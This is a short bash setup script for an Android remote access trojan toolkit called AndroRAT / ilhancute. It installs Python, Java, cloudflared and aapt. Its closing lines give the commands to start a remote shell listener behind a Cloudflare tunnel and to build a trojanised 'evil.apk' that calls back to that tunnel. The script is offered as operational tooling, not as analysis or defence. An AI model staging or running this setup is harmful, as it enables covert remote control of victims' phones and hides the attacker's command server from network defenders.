#!/bin/bash
# setup.sh - Install the prerequisites for AndroRAT / ilhancute.
# Works on Debian/Ubuntu/Kali and most other Linux distros.
set -e

echo "== Checking python3 =="
python3 --version || { echo "python3 not found. Install python3."; exit 1; }

echo "== Checking java =="
java -version 2>&1 | head -1 || { echo "java not found. Install a JRE/JDK (e.g. 'apt install default-jre-headless')."; exit 1; }

echo "== Checking pip3 =="
python3 -m pip --version >/dev/null 2>&1 || { echo "pip3 not found. Install python3-pip."; exit 1; }

echo "== Installing python requirements =="
python3 -m pip install -r requirements.txt || true

echo "== Checking cloudflared =="
if ! command -v cloudflared >/dev/null 2>&1; then
    echo "cloudflared not found, downloading it..."
    ARCH=$(uname -m)
    case "$ARCH" in
        x86_64) ASSET="cloudflared-linux-amd64" ;;
        aarch64|arm64) ASSET="cloudflared-linux-arm64" ;;
        *) echo "Unsupported architecture: $ARCH"; exit 1 ;;
    esac
    URL="https://github.com/cloudflare/cloudflared/releases/latest/download/${ASSET}"
    curl -sL --max-time 120 -o /tmp/cloudflared "$URL"
    chmod +x /tmp/cloudflared
    if [ "$(id -u)" = "0" ]; then
        cp /tmp/cloudflared /usr/local/bin/cloudflared
    else
        cp /tmp/cloudflared "$HOME/.local/bin/cloudflared" 2>/dev/null || cp /tmp/cloudflared ./cloudflared
    fi
fi
cloudflared version

echo "== Installing aapt/aapt2 (for rebuilding the apk) =="
if ! command -v aapt >/dev/null 2>&1 || ! command -v aapt2 >/dev/null 2>&1; then
    apt-get install -y aapt aapt2 2>/dev/null || apt-get install -y aapt 2>/dev/null || true
fi

echo "== All prerequisites installed. Next steps:"
echo "  python3 ilhancute/ilhancute.py --shell --tunnel      # start the interpreter behind a Cloudflare tunnel"
echo "  python3 ilhancute/ilhancute.py --build --tunnel -o evil.apk   # build the apk (config gets the tunnel hostname)"
echo "  python3 ilhancute/ilhancute.py --shell -i 1.2.3.4 -p 8000   # original mode without tunnel"
